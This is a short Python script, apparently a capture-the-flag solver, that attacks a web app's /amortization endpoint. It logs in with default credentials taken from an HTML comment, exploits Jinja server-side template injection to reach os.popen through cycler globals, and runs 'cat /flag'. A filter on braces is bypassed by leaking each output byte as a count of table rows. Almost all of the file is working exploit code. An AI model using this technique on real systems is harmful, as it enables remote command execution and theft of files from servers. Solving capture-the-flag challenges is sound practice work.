import sys, re, urllib.request, urllib.parse, http.cookiejar
base = sys.argv[1].rstrip('/')
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
def get(p, data=None):
    if data is not None: data = urllib.parse.urlencode(data).encode()
    return op.open(base + p, data).read().decode(errors='replace')
# default creds test:test (HTML comment on /login)
get('/login', {'username': 'test', 'password': 'test'})
# /amortization puts `term` inside {% for row in range(term) %} and forbids { } %.
# The output never shows the expression, only the row count: encode each flag byte as a row count.
rce = "cycler.__init__.__globals__.os.popen('cat /flag').read()"
def rows(expr):
    body = get('/amortization?term=' + urllib.parse.quote(expr))
    return body.count('<td>N/A</td>') // 2
bi = "cycler.__init__.__globals__.__builtins__"  # len/ord are not Jinja globals
n = rows('%s.len(%s)' % (bi, rce))
flag = ''.join(chr(rows('%s.ord(%s[%d])' % (bi, rce, i))) for i in range(n))
m = re.search(r'FLAG\{[^}]+\}', flag)
if not m: print(flag); sys.exit(1)
print(m.group(0))
